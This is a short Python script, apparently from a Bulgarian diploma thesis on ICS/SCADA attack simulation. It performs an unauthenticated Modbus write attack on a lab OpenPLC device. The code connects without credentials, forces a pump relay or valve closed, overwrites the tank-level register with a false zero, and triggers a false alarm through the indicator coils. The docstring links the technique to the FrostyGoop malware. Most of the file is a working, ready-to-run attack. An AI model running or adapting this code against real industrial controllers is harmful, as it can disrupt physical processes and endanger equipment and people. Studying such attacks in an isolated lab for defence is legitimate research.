#!/usr/bin/env python3
"""
Атака 3 — Неоторизиран Modbus запис (T0855 Unauthorized Command Message)
Тактика: TA0105 Impair Process Control.

Дипломна работа: "Симулиране и анализ на кибератаки срещу ICS/SCADA системи".
Изпълнение САМО в изолираната лабораторна мрежа върху собствения стенд.

Механизъм: без никаква автентикация клиент от мрежата пише директно в
Modbus регистрите/coils на PLC-то и манипулира физическия процес.
Същият механизъм е сърцевината на malware FrostyGoop (Лвов, януари 2024).

Цел: 192.168.10.10:502 (OpenPLC)
  Coil 0  = pump_relay   -> реле/клапа
  Coil 1  = green_led
  Coil 2  = red_led
  HR 0    = tank_level

Стартиране:  python3 attack3_write.py
Изисква:     pip install pymodbus   (тестван с 3.13)
"""

from pymodbus.client import ModbusTcpClient
import time

TARGET = "192.168.10.10"
PORT   = 502
UNIT   = 1

client = ModbusTcpClient(TARGET, port=PORT, timeout=3)

t0 = time.time()
if client.connect():
    print("[+] Свързан без автентикация към", f"{TARGET}:{PORT}")

    # Принудително затваряне на клапа (Coil 0 = False)
    client.write_coil(0, False, device_id=UNIT)
    print("[+] pump_relay -> False (клапа затворена)")

    # Фалшиво ниво на резервоара -> 0%
    client.write_register(0, 0, device_id=UNIT)
    print("[+] tank_level -> 0 (фалшива стойност)")

    # Активиране на аларма
    client.write_coil(2, True, device_id=UNIT)    # червен LED
    client.write_coil(1, False, device_id=UNIT)   # зелен LED изгасва
    print("[+] red_led -> True, green_led -> False (фалшива аларма)")

    client.close()
    dt = time.time() - t0
    print(f"[+] Атаката завърши за {dt:.2f} секунди")
else:
    print("[-] Неуспешна връзка към целта")
